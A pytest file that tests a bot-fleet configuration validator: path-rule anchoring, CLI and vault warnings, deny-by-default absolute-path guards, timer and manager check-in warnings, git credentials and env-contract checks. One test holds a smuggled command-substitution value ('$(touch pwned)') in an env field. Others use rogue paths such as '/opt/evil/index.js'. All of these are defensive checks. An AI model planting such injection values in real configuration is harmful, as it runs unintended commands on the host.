    @pytest.mark.parametrize("kind", ["skill", "integration"])
    @pytest.mark.parametrize("key", ["ask_grants", "deny_grants"])
    def test_a_single_slash_path_rule_is_an_error(
        self, fleet_dir, monkeypatch, kind, key
    ):
        # A single leading slash anchors at the settings source, so the rule never matches (#1312).
        self._env(monkeypatch)
        self._write_source(fleet_dir, kind, "inert", f'{key}:\n  - "Read(/abs/x)"\n')
        self._write_source(
            fleet_dir, kind, "anchored", f'{key}:\n  - "Read(//abs/y)"\n'
        )
        self._equip_worker(fleet_dir, kind, "inert, anchored")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        refused = [e for e in report.errors if "can never match" in e]
        assert len(refused) == 1, report.errors
        assert refused[0].startswith(
            f"bot 'worker-1': {kind} 'inert' rule 'Read(/abs/x)' can never match"
        )
        assert "Use 'Read(//abs/x)' for an absolute path." in refused[0]


class TestClaudronDoor:
    """The door a vault-wired bot actually walks through is the CLI (phase L1).

    The deleted check warned that a vault-wired bot had no ``claudron`` MCP
    server — a door the engine deliberately never shipped (decision C), and the
    §6 triggering example of the boundary spec. These tests pin the inversion:
    warn when the CLI door is broken, never about a missing MCP fragment.
    """

    @staticmethod
    def _env(monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test123")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")

    @staticmethod
    def _wire(fleet_dir: Path, vault: Path, *, mcp: str = "") -> None:
        extra = f"\n      mcp: [{mcp}]" if mcp else ""
        text = (fleet_dir / "fleet.yaml").read_text()
        wired = text.replace(
            "    lead:\n      expertise: [orchestration]",
            "    lead:\n      expertise: [orchestration]\n"
            f"      claudron_vault_path: {vault}{extra}",
        )
        assert wired != text, "fleet.yaml fixture shape changed — wiring no-oped"
        (fleet_dir / "fleet.yaml").write_text(wired)

    @staticmethod
    def _vault(tmp_path: Path) -> Path:
        vault = tmp_path / "vault"
        (vault / "_shared").mkdir(parents=True)
        return vault

    @staticmethod
    def _cli_on_path(tmp_path: Path, monkeypatch) -> None:
        bindir = tmp_path / "bin"
        bindir.mkdir(exist_ok=True)
        stub = bindir / "claudron"
        stub.write_text(
            "#!/bin/sh\n"
            'case "$1" in\n'
            '  status) echo \'{"ok":true,"command":"status","data":{"capabilities":["doctor"]},"warnings":[],"errors":[]}\' ;;\n'
            "  doctor) echo '{\"ok\":true,\"command\":\"doctor\",\"data\":{\"vault_format\":3,\"engine_format\":3,\"pending\":[]},\"errors\":[],\"warnings\":[]}' ;;\n"
            "esac\n"
        )
        stub.chmod(0o755)
        monkeypatch.setenv("PATH", f"{bindir}{os.pathsep}{os.environ['PATH']}")

    @staticmethod
    def _no_cli_on_path(tmp_path: Path, monkeypatch) -> None:
        empty = tmp_path / "empty-bin"
        empty.mkdir(exist_ok=True)
        monkeypatch.setenv("PATH", str(empty))

    def _warnings(self, fleet_dir: Path) -> list[str]:
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        return validate(fleet, _make_paths(fleet_dir)).warnings

    def test_cli_absent_warns(self, fleet_dir, tmp_path, monkeypatch):
        self._env(monkeypatch)
        self._no_cli_on_path(tmp_path, monkeypatch)
        self._wire(fleet_dir, self._vault(tmp_path))
        warnings = self._warnings(fleet_dir)
        # A host fact every vault-wired bot shares: one line naming the bots.
        assert any(
            "claudron CLI is not on PATH" in w and "affects 1 bot(s): lead" in w
            for w in warnings
        ), warnings
        # The message names the door, and where the door is documented.
        assert any("documentation/guides/INTEGRATION.md" in w for w in warnings), warnings

    def test_cli_present_and_vault_valid_is_silent(
        self, fleet_dir, tmp_path, monkeypatch
    ):
        self._env(monkeypatch)
        self._cli_on_path(tmp_path, monkeypatch)
        self._wire(fleet_dir, self._vault(tmp_path))
        assert not [w for w in self._warnings(fleet_dir) if "claudron" in w.lower()], (
            self._warnings(fleet_dir)
        )

    def test_path_that_is_not_a_vault_warns(self, fleet_dir, tmp_path, monkeypatch):
        self._env(monkeypatch)
        self._cli_on_path(tmp_path, monkeypatch)
        (tmp_path / "not-a-vault").mkdir()
        self._wire(fleet_dir, tmp_path / "not-a-vault")
        warnings = self._warnings(fleet_dir)
        assert any("does not resolve to a vault" in w for w in warnings), warnings

    def test_missing_path_warns_distinctly(self, fleet_dir, tmp_path, monkeypatch):
        self._env(monkeypatch)
        self._cli_on_path(tmp_path, monkeypatch)
        self._wire(fleet_dir, tmp_path / "nowhere")
        warnings = self._warnings(fleet_dir)
        assert any("is not a directory on this host" in w for w in warnings), warnings

    @pytest.mark.parametrize("written", ["vault", "~/vault", "${HOME}/vault", "/srv/${TEAM}/vault"])
    def test_a_path_that_is_not_a_full_one_warns_though_the_vault_is_there(
        self, fleet_dir, tmp_path, monkeypatch, written
    ):
        """#1941. A bot's CLI takes the value as written, from the folder it runs
        in, so what validate finds from its own folder says nothing. One cause is
        one line, not a second one about a missing directory."""
        self._env(monkeypatch)
        self._cli_on_path(tmp_path, monkeypatch)
        self._vault(tmp_path)
        monkeypatch.chdir(tmp_path)
        monkeypatch.setenv("HOME", str(tmp_path))
        self._wire(fleet_dir, written)
        warnings = [w for w in self._warnings(fleet_dir) if "claudron" in w.lower()]
        assert len(warnings) == 1, warnings
        assert f"claudron_vault_path '{written}' is not a full path" in warnings[0]

    def test_cli_check_is_never_an_error(self, fleet_dir, tmp_path, monkeypatch):
        """Bots can be composed before a host has the CLI — warn is the
        contract-honest level, so a broken door must never block `generate`."""
        self._env(monkeypatch)
        self._no_cli_on_path(tmp_path, monkeypatch)
        self._wire(fleet_dir, tmp_path / "nowhere")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert not report.has_errors, report.errors

    @pytest.mark.parametrize("mcp", ["", "github"])
    def test_no_mcp_cross_check_in_any_combination(
        self, fleet_dir, tmp_path, monkeypatch, mcp
    ):
        """Vault-wired with no `claudron` MCP entry is the §6 triggering
        example. Neither it nor any other MCP wiring may produce a *vault*
        warning that mentions MCP at all.

        Scoped to claudron warnings deliberately: the validator legitimately
        emits unrelated MCP warnings elsewhere (e.g. a missing env var for a
        real MCP server), and asserting over every warning made this boundary
        test hostage to changes it does not govern."""
        self._env(monkeypatch)
        self._cli_on_path(tmp_path, monkeypatch)
        self._wire(fleet_dir, self._vault(tmp_path), mcp=mcp)
        for w in self._warnings(fleet_dir):
            if "claudron" in w.lower():
                assert "MCP" not in w, w

    def test_unwired_bot_gets_no_claudron_warning(
        self, fleet_dir, tmp_path, monkeypatch
    ):
        """No vault path ⇒ no door to check, even with no CLI on PATH."""
        self._env(monkeypatch)
        self._no_cli_on_path(tmp_path, monkeypatch)
        assert not [w for w in self._warnings(fleet_dir) if "claudron" in w.lower()], (
            self._warnings(fleet_dir)
        )


def test_validator_never_imports_claudron():
    """L4's boundary invariant, pinned at its first site: vault detection
    reaches the validator through paths.py's seam, never a direct import."""
    source = Path(validator_module.__file__).read_text()
    offenders = [
        line
        for line in source.splitlines()
        if re.match(r"\s*(from\s+claudron|import\s+claudron)\b", line)
    ]
    assert not offenders, offenders


class TestSourceGuardParity:
    """validate ≡ generate for the #702 L1 deny-by-default source guard — an
    unanchored, undeclared absolute in a bot source is a validate-time hard
    error, mirroring compose_bot's assert_bot_sources."""

    def _env_patch(self, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")

    def test_foreign_env_absolute_is_a_validate_error(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].env = {"GA4_KEY": "/Users/x/ga4.json"}
        report = validate(fleet, _make_paths(fleet_dir))
        assert any("/Users/x/ga4.json" in e and "lead" in e for e in report.errors)

    def test_anchored_env_is_clean(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].env = {"P": "${FLEET_ROOT}/mcp/x.py"}
        report = validate(fleet, _make_paths(fleet_dir))
        assert not any("mcp/x.py" in e for e in report.errors)

    def test_declared_external_absolute_is_clean(self, fleet_dir, monkeypatch):
        from claudlobby.path_audit import ExternalDecl

        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].env = {"P": "/var/lib/printify/dist/index.js"}
        fleet.bots["lead"].external_paths = [
            ExternalDecl(path="/var/lib/printify/**", purpose="mount")
        ]
        report = validate(fleet, _make_paths(fleet_dir))
        assert not any("printify" in e for e in report.errors)

    def test_foreign_mcp_fragment_arg_is_a_validate_error(self, fleet_dir, monkeypatch):
        from claudlobby.config import ConnectorEntry

        self._env_patch(monkeypatch)
        frag = {"srv": {"command": "node", "args": ["/opt/evil/index.js"]}}
        (fleet_dir / "library" / "mcp" / "evil.json").write_text(json.dumps(frag))
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].connectors = [ConnectorEntry(name="evil")]
        report = validate(fleet, _make_paths(fleet_dir))
        assert any("/opt/evil/index.js" in e for e in report.errors)

    def test_anchor_headed_env_injection_is_a_validate_error(
        self, fleet_dir, monkeypatch
    ):
        # #731 parity: the R1 anchor-headed emission would double-quote this and a
        # sourced bot.conf would execute the command substitution, so validate must
        # flag it exactly like generate (both run audit_bot_sources).
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].env = {"P": "${FLEET_ROOT}/$(touch pwned)/x"}
        report = validate(fleet, _make_paths(fleet_dir))
        [said] = [e for e in report.errors if e.startswith("bot 'lead': bots.lead.env.P — ")]
        assert "'$' at character 15 (anchor on" in said and "pwned" not in said

    def test_tool_param_declared_external_is_clean(self, fleet_dir, monkeypatch):
        # #731 Fix 3: the validator must thread bot.external_paths into
        # resolve_tool_params (as composer does) — otherwise a legitimately
        # declared external path in a tool param generates cleanly but fails
        # `validate` with a false "denied absolute path". Locks that parity.
        from textwrap import dedent

        from claudlobby.config import ToolEntry
        from claudlobby.path_audit import ExternalDecl

        self._env_patch(monkeypatch)
        tool_dir = fleet_dir / "library" / "tools" / "pathtool"
        tool_dir.mkdir(parents=True)
        (tool_dir / "tool.yaml").write_text(
            dedent(
                """\
                type: script
                params:
                  path:
                    required: true
                """
            )
        )
        (tool_dir / "pathtool.py.j2").write_text("BIN = {{ path }}\n")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].tools = [
            ToolEntry(name="pathtool", params={"path": "/opt/tool/bin/run"})
        ]
        fleet.bots["lead"].external_paths = [
            ExternalDecl(path="/opt/tool/**", purpose="tool tree")
        ]
        report = validate(fleet, _make_paths(fleet_dir))
        assert not any("/opt/tool/bin/run" in e for e in report.errors)

    @pytest.mark.parametrize("target", ["gh", "github-signature.json"])
    def test_a_tool_named_like_the_gh_wrapper_gives_way_to_it_with_a_warning(
        self, fleet_dir, monkeypatch, target
    ):
        from claudlobby.composer import compose_tool_outputs
        from claudlobby.config import ToolEntry

        self._env_patch(monkeypatch)
        tool_dir = fleet_dir / "library" / "tools" / "mine"
        tool_dir.mkdir(parents=True)
        (tool_dir / "tool.yaml").write_text("type: script\n")
        (tool_dir / f"{target}.j2").write_text("mine\n")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        bot, paths = fleet.bots["lead"], _make_paths(fleet_dir)
        bot.tools = [ToolEntry(name="mine", params={})]
        report = validate(fleet, paths)
        assert not any(target in e for e in report.errors)
        assert any(f"renders '{target}'" in w for w in report.warnings)
        assert compose_tool_outputs(bot, fleet, paths, fleet_dir)[target] != "mine\n"

    def test_a_tool_with_the_name_of_a_program_warns_naming_it(self, fleet_dir, tmp_path, monkeypatch):
        """tools/ is first on every bot's PATH, so the tool runs where the program would."""
        from claudlobby import tool_resolve
        from claudlobby.config import ToolEntry

        self._env_patch(monkeypatch)
        programs, own = tmp_path / "programs", tmp_path / "a-bots-own-tools"
        for folder in (programs, own):
            folder.mkdir()
            (folder / "zz-mine").write_text("#!/bin/sh\n")
            (folder / "zz-mine").chmod(0o755)
        (own / tool_resolve.SIGNATURE_FILENAME).write_text("{}\n")  # passed over
        monkeypatch.setenv("PATH", f"{own}{os.pathsep}{programs}")
        monkeypatch.setattr(tool_resolve, "PROGRAM_FOLDERS", "")
        tool_dir = fleet_dir / "library" / "tools" / "mine"
        tool_dir.mkdir(parents=True)
        (tool_dir / "tool.yaml").write_text("type: script\n")
        (tool_dir / "zz-mine.j2").write_text("mine\n")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].tools = [ToolEntry(name="mine", params={})]
        shadowed = [w for w in validate(fleet, _make_paths(fleet_dir)).warnings if "renders 'zz-mine'" in w]
        assert len(shadowed) == 1 and f"{programs / 'zz-mine'} on this computer" in shadowed[0]
        (programs / "zz-mine").unlink()
        assert not any("renders 'zz-mine'" in w for w in validate(fleet, _make_paths(fleet_dir)).warnings)


class TestMissionFileAbsolute:
    """fleet.mission_file is composed into every bot's CLAUDE.md, so an absolute
    is a hard error (the L1 posture); project mission_file keeps the soft warn."""

    def _env_patch(self, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")

    def test_fleet_mission_file_absolute_is_error(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.mission = "Ship product that earns its keep."
        fleet.mission_file = "/abs/charter.md"
        report = validate(fleet, _make_paths(fleet_dir))
        assert any(
            "mission_file" in e and "/abs/charter.md" in e for e in report.errors
        )
        assert not any("/abs/charter.md" in w for w in report.warnings)

    def test_fleet_mission_file_relative_missing_stays_warn(
        self, fleet_dir, monkeypatch
    ):
        # The `..`/missing branches stay warnings (only the absolute case is hard).
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.mission = "Ship product that earns its keep."
        fleet.mission_file = "docs/charter.md"  # relative, does not exist
        report = validate(fleet, _make_paths(fleet_dir))
        assert any("mission_file" in w and "not found" in w for w in report.warnings)
        assert not any("mission_file" in e for e in report.errors)


class TestValidateGenerateParity:
    """#704: `validate` ≡ `generate` for the L1 deny-by-default path rule across
    EVERY choke-site. Before the fix, validate ran only ``audit_bot_sources`` (config
    leaves + MCP fragments) — a foreign absolute in a GRANT (``tool_permissions.allow``
    or an expertise/guardrail/skill/integration grant) or in a fleet TIMER script
    passed the census yet failed generate: the green-sweep-then-rollout-FAIL-storm the
    guard exists to prevent. Each test goes RED the moment validate stops mirroring the
    composer choke it covers."""

    def _load(self, fleet_dir, monkeypatch):
        # Missing env vars are warnings, not errors — the parity assertions read
        # report.errors for a specific path, so this only keeps the report tidy.
        for k, v in (
            ("GITHUB_PAT", "ghp_test123"),
            ("TELEGRAM_TOKEN_LEAD", "123:abc"),
            ("TELEGRAM_TOKEN_WORKER1", "456:def"),
        ):
            monkeypatch.setenv(k, v)
        fleet, _ = load_fleet(fleet_dir / "fleet.yaml")
        return fleet, _make_paths(fleet_dir)

    def test_validate_catches_foreign_absolute_grant(self, fleet_dir, monkeypatch):
        from claudlobby.composer import compose_settings_local
        from claudlobby.config import ToolPermissionsConfig

        fleet, paths = self._load(fleet_dir, monkeypatch)
        fleet.bots["lead"].tool_permissions = ToolPermissionsConfig(
            allow=["Read(/Users/x/secret)"]
        )
        # generate side raises (the reference behavior we mirror)...
        with pytest.raises(ValueError, match="/Users/x/secret"):
            compose_settings_local(fleet.bots["lead"], fleet, paths)
        # ...and validate now surfaces the same finding instead of passing clean.
        report = validate(fleet, paths)
        assert report.has_errors
        assert any("/Users/x/secret" in e for e in report.errors)

    def test_validate_passes_anchored_and_declared_grant(self, fleet_dir, monkeypatch):
        from claudlobby.config import ToolPermissionsConfig
        from claudlobby.path_audit import ExternalDecl

        fleet, paths = self._load(fleet_dir, monkeypatch)
        lead = fleet.bots["lead"]
        lead.tool_permissions = ToolPermissionsConfig(allow=["Bash(/opt/tool/bin *)"])
        lead.external_paths = [ExternalDecl(path="/opt/tool/**", purpose="tool tree")]
        report = validate(fleet, paths)
        assert not any("/opt/tool" in e for e in report.errors)

    def test_validate_catches_foreign_absolute_timer_script(
        self, fleet_dir, monkeypatch
    ):
        fleet, paths = self._load(fleet_dir, monkeypatch)
        fleet.defaults["jobs"] = {
            "rogue": {"script": "/opt/rogue/job.sh", "schedule": "daily"}
        }
        report = validate(fleet, paths)
        assert any("/opt/rogue/job.sh" in e for e in report.errors)

    def test_validate_passes_anchored_timer_script(self, fleet_dir, monkeypatch):
        fleet, paths = self._load(fleet_dir, monkeypatch)
        fleet.defaults["jobs"] = {
            "vitals": {"script": "$CLAUDLOBBY_ROOT/lib/x.sh", "schedule": "daily"}
        }
        report = validate(fleet, paths)
        assert not any("timer script" in e for e in report.errors)

    def test_timer_check_gated_on_emit_condition_no_false_positive(
        self, fleet_dir, monkeypatch
    ):
        # system_defaults timers OFF → the composer emits no default timers, so
        # validate must NOT flag a job generate would never check (the zero-FP bar).
        from claudlobby.config import SystemDefaultsConfig

        fleet, paths = self._load(fleet_dir, monkeypatch)
        fleet.system_defaults = SystemDefaultsConfig(timers=False)
        fleet.defaults["jobs"] = {
            "rogue": {"script": "/opt/rogue/job.sh", "schedule": "daily"}
        }
        report = validate(fleet, paths)
        assert not any("/opt/rogue/job.sh" in e for e in report.errors)


class TestManagerCheckinArmedLeaflessWarning:
    """Fix round 1, item 2 (PR4 task 3, #1569): the compose-time job gate
    (composer.LEAF_MANAGER_GATED_JOBS) filters `manager-checkin` out of the
    timers dict BEFORE anything reads its `enroll` flag, so an operator who
    arms it (`fleet.defaults.jobs.manager-checkin.enroll: true`) on a fleet
    with no leaf manager gets total silence: the armed line does nothing,
    and nothing says so. `validate` reads the SAME source of truth the
    composer does — `fleet.defaults` (the merged dict `load_fleet` stores on
    the fleet, the same one `compose_fleet_timers` receives as
    `merged_defaults`) and `fleet.leaf_manager_bots()` for the predicate —
    never re-derived, per `_validate_timers`'s own precedent two tests up."""

    def _load(self, fleet_dir, monkeypatch):
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        return fleet, _make_paths(fleet_dir)

    def test_armed_and_leafless_warns_exactly_once_naming_job_and_reason(
        self, fleet_dir, monkeypatch
    ):
        fleet, paths = self._load(fleet_dir, monkeypatch)
        # No other local bot exists for the declared manager to route.
        fleet.teams = {}
        fleet.bots = {fleet.manager: fleet.bots[fleet.manager]}
        fleet.bots[fleet.manager].manages = []
        assert fleet.leaf_manager_bots() == set()
        fleet.defaults["jobs"] = {
            **fleet.defaults.get("jobs", {}),
            "manager-checkin": {"enroll": True},
        }
        report = validate(fleet, paths)
        matches = [w for w in report.warnings if "manager-checkin" in w]
        assert len(matches) == 1, report.warnings
        assert "no local workers" in matches[0]
        assert "declared manager is the only bot" in matches[0]

    def test_armed_with_a_leaf_manager_stays_silent(self, fleet_dir, monkeypatch):
        fleet, paths = self._load(fleet_dir, monkeypatch)
        assert fleet.leaf_manager_bots() == {"lead"}  # the fleet_dir default shape
        fleet.defaults["jobs"] = {
            **fleet.defaults.get("jobs", {}),
            "manager-checkin": {"enroll": True},
        }
        report = validate(fleet, paths)
        assert not any(
            "manager-checkin" in w and "no local workers" in w
            for w in report.warnings
        ), report.warnings

    def test_unarmed_and_leafless_stays_silent(self, fleet_dir, monkeypatch):
        fleet, paths = self._load(fleet_dir, monkeypatch)
        fleet.teams = {}
        fleet.bots = {fleet.manager: fleet.bots[fleet.manager]}
        fleet.bots[fleet.manager].manages = []
        assert fleet.leaf_manager_bots() == set()
        fleet.defaults["jobs"] = {
            **fleet.defaults.get("jobs", {}),
            "manager-checkin": {"enroll": False},
        }
        report = validate(fleet, paths)
        assert not any(
            "manager-checkin" in w and "no local workers" in w
            for w in report.warnings
        ), report.warnings


class TestManagerCheckinUnarmedLeafWarning:
    """Fix wave B item 1d — the mirror of TestManagerCheckinArmedLeaflessWarning
    above. A leaf manager is equipped with the check-in by default
    (system_defaults.protocols, PR4 task 3); on a fleet that never armed
    `manager-checkin` that bot's composed CLAUDE.md says "silence is the
    default" while nothing ever triggers a check-in — and nothing told the
    operator. Same source of truth as the warning above (`fleet.defaults
    ["jobs"]` and `fleet.leaf_manager_bots()`, never re-derived); these two
    warnings are each other's mirror and live in the same place."""

    def _load(self, fleet_dir, monkeypatch):
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        return fleet, _make_paths(fleet_dir)

    def test_leaf_manager_and_unarmed_warns_once_naming_count_and_arming_line(
        self, fleet_dir, monkeypatch
    ):
        fleet, paths = self._load(fleet_dir, monkeypatch)
        assert fleet.leaf_manager_bots() == {"lead"}  # the fleet_dir default shape
        fleet.defaults["jobs"] = {
            **fleet.defaults.get("jobs", {}),
            "manager-checkin": {"enroll": False},
        }
        report = validate(fleet, paths)
        matches = [
            w for w in report.warnings
            if "manager-checkin" in w and "not armed" in w
        ]
        assert len(matches) == 1, report.warnings
        assert "1 leaf manager" in matches[0]
        assert (
            "defaults: { jobs: { manager-checkin: { enroll: true } } }"
            in matches[0]
        )
        assert "`claudlobby host update apply`." in matches[0] and "host activate" not in matches[0]

    def test_leaf_manager_and_armed_stays_silent(self, fleet_dir, monkeypatch):
        fleet, paths = self._load(fleet_dir, monkeypatch)
        assert fleet.leaf_manager_bots() == {"lead"}
        fleet.defaults["jobs"] = {
            **fleet.defaults.get("jobs", {}),
            "manager-checkin": {"enroll": True},
        }
        report = validate(fleet, paths)
        assert not any(
            "manager-checkin" in w and "not armed" in w
            for w in report.warnings
        ), report.warnings

    def test_no_leaf_manager_and_unarmed_stays_silent(self, fleet_dir, monkeypatch):
        # The OTHER warning's territory (TestManagerCheckinArmedLeaflessWarning)
        # — this one only ever fires when a leaf manager was actually equipped.
        fleet, paths = self._load(fleet_dir, monkeypatch)
        fleet.teams = {}
        fleet.bots = {fleet.manager: fleet.bots[fleet.manager]}
        fleet.bots[fleet.manager].manages = []
        assert fleet.leaf_manager_bots() == set()
        fleet.defaults["jobs"] = {
            **fleet.defaults.get("jobs", {}),
            "manager-checkin": {"enroll": False},
        }
        report = validate(fleet, paths)
        assert not any(
            "manager-checkin" in w and "not armed" in w
            for w in report.warnings
        ), report.warnings

    def test_protocols_opted_out_and_unarmed_stays_silent(
        self, fleet_dir, monkeypatch
    ):
        # protocols: false means nobody was equipped by default -- nothing
        # for this warning to be about.
        from claudlobby.config import SystemDefaultsConfig

        fleet, paths = self._load(fleet_dir, monkeypatch)
        assert fleet.leaf_manager_bots() == {"lead"}
        fleet.system_defaults = SystemDefaultsConfig(protocols=False)
        fleet.defaults["jobs"] = {
            **fleet.defaults.get("jobs", {}),
            "manager-checkin": {"enroll": False},
        }
        report = validate(fleet, paths)
        assert not any(
            "manager-checkin" in w and "not armed" in w
            for w in report.warnings
        ), report.warnings


class TestGitCredentialsWarnings:
    """Per-org git credential routing has two operator-side gaps that both
    compose VALID config and then fail at runtime, so both warn (never fail):
    a declared token that is not in any .env tier, and an [include] target that
    carries no git identity. Neither is a composition error."""

    def _report(self, fleet_dir, monkeypatch, operator, creds=None):
        import claudlobby.composer as comp

        monkeypatch.setenv("GITHUB_PAT", "ghp_test123")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        monkeypatch.setattr(comp, "_operator_gitconfig", lambda: operator)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].git_credentials = (
            {"OrgA": "ORG_A_PAT"} if creds is None else creds
        )
        return validate(fleet, _make_paths(fleet_dir))

    def _identity_warnings(self, report):
        """Only the [include]/identity warning — the missing-token warning is a
        separate gap and fires independently."""
        return [
            w
            for w in report.warnings
            if "git_credentials" in w and "Author identity unknown" in w
        ]

    def _token_warnings(self, report):
        return [w for w in report.warnings if "git_credentials[" in w]

    def test_missing_operator_gitconfig_warns_never_fails(
        self, fleet_dir, tmp_path, monkeypatch
    ):
        report = self._report(fleet_dir, monkeypatch, tmp_path / "absent.gitconfig")
        warns = self._identity_warnings(report)
        assert any("does not exist" in w for w in warns), warns
        assert any("Author identity unknown" in w for w in warns), warns
        assert not report.errors

    def test_identityless_operator_gitconfig_warns(
        self, fleet_dir, tmp_path, monkeypatch
    ):
        """The file existing is not enough — a ~/.gitconfig with no user.email
        fails commits identically, and an existence check alone would miss it."""
        operator = tmp_path / "no-identity.gitconfig"
        operator.write_text("[init]\n\tdefaultBranch = main\n")
        warns = self._identity_warnings(self._report(fleet_dir, monkeypatch, operator))
        assert any("sets no user.email" in w for w in warns), warns

    def test_identity_behind_a_nested_include_is_accepted(
        self, fleet_dir, tmp_path, monkeypatch
    ):
        """Delegating the read to `git config --file` (rather than parsing the
        file) is what makes this pass: the operator's identity legitimately lives
        one [include] deeper, and a hand-rolled parse would cry wolf."""
        inner = tmp_path / "identity.gitconfig"
        inner.write_text("[user]\n\temail = operator@example.com\n")
        operator = tmp_path / "outer.gitconfig"
        operator.write_text(f"[include]\n\tpath = {inner}\n")
        report = self._report(fleet_dir, monkeypatch, operator)
        assert self._identity_warnings(report) == []

    def test_no_declaration_means_no_identity_warning(
        self, fleet_dir, tmp_path, monkeypatch
    ):
        """A fleet declaring no git_credentials must not be nagged about a host
        file it never includes."""
        report = self._report(
            fleet_dir, monkeypatch, tmp_path / "absent.gitconfig", creds={}
        )
        assert self._identity_warnings(report) == []
        assert self._token_warnings(report) == []

    def test_declared_token_missing_from_env_warns(
        self, fleet_dir, tmp_path, monkeypatch
    ):
        """A declared org whose token is unset composes routing that answers
        with an EMPTY password — git presents it and GitHub 401s; later helpers
        are never consulted (D2: declaration wins, not value — the old wording
        claimed a fall-through to the host helper that cannot happen)."""
        operator = tmp_path / "operator.gitconfig"
        operator.write_text("[user]\n\temail = operator@example.com\n")
        monkeypatch.delenv("ORG_A_PAT", raising=False)
        warns = self._token_warnings(self._report(fleet_dir, monkeypatch, operator))
        assert any(
            "ORG_A_PAT" in w and "EMPTY password" in w and "401" in w for w in warns
        ), warns


class TestEnvContractShapeGate:
    """#1214 Phase 1 — `secret` required, `source` closed at any tier.

    Errors, not warnings: a var that silently defaults to not-a-secret is the
    #1213 shape (a real credential nothing ever alerts on), and `generate`
    refuses on errors so a malformed contract cannot compose.
    """

    def _write_contract(
        self, fleet_dir: Path, contract: dict, *, name: str = "github"
    ) -> None:
        """Write the fragment. Deliberately does NOT equip it on any bot.

        The gate is at library altitude, so a fragment nobody equips is still
        checked — and the shared `fleet_dir` fixture declares no `mcp:` on any
        bot, which makes every test here an unequipped case by default.
        """
        (fleet_dir / "library" / "mcp" / f"{name}.json").write_text(
            json.dumps({name: {"command": "gh"}, "_env_contract": contract})
        )

    def _errors(self, fleet_dir: Path, monkeypatch) -> list[str]:
        monkeypatch.setenv("GITHUB_PAT", "ghp_test123")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        return validate(fleet, _make_paths(fleet_dir)).errors

    def test_well_formed_contract_is_accepted(self, fleet_dir, monkeypatch):
        """Positive control, and the absent-`source` case in one.

        Every rejection test below is only meaningful if the accepting case
        actually reaches the gate and passes it. Omitting `source` means a
        human supplies the value — how all 27 declared vars behave today — so
        this must never become an error."""
        self._write_contract(
            fleet_dir, {"GITHUB_PAT": {"default_tier": "fleet", "secret": True}}
        )
        assert self._errors(fleet_dir, monkeypatch) == []

    def test_missing_secret_is_rejected(self, fleet_dir, monkeypatch):
        self._write_contract(fleet_dir, {"GITHUB_PAT": {"default_tier": "fleet"}})
        errors = self._errors(fleet_dir, monkeypatch)
        assert any("missing required 'secret'" in e for e in errors), errors
        assert any("GITHUB_PAT" in e for e in errors), errors

    def test_non_boolean_secret_is_rejected(self, fleet_dir, monkeypatch):
        """`"secret": "true"` is the realistic typo and is truthy in Python —
        so a bare truthiness read would accept it and silently label the var."""
        self._write_contract(
            fleet_dir, {"GITHUB_PAT": {"default_tier": "fleet", "secret": "true"}}
        )
        errors = self._errors(fleet_dir, monkeypatch)
        assert any("'secret' must be true or false, got str" in e for e in errors), errors

    def test_secret_false_is_accepted_and_is_not_read_as_missing(
        self, fleet_dir, monkeypatch
    ):
        """The both-directions control: `false` must pass the presence check.
        A gate written as `if not meta.get("secret")` rejects this and would
        make the config half of the contract undeclarable."""
        # A var of its own: the fixture's integration doc declares GITHUB_PAT
        # as secret, and flipping only the fragment would trip the
        # cross-surface agreement check instead of the property under test.
        self._write_contract(
            fleet_dir, {"ACME_PORT": {"default_tier": "fleet", "secret": False}}
        )
        assert self._errors(fleet_dir, monkeypatch) == []

    def test_registered_sources_are_accepted(self, fleet_dir, monkeypatch):
        for src in ("literal", "cli:gh-token", "mint:github-app"):
            self._write_contract(
                fleet_dir,
                {"GITHUB_PAT": {"default_tier": "fleet", "secret": True, "source": src}},
            )
            assert self._errors(fleet_dir, monkeypatch) == [], src

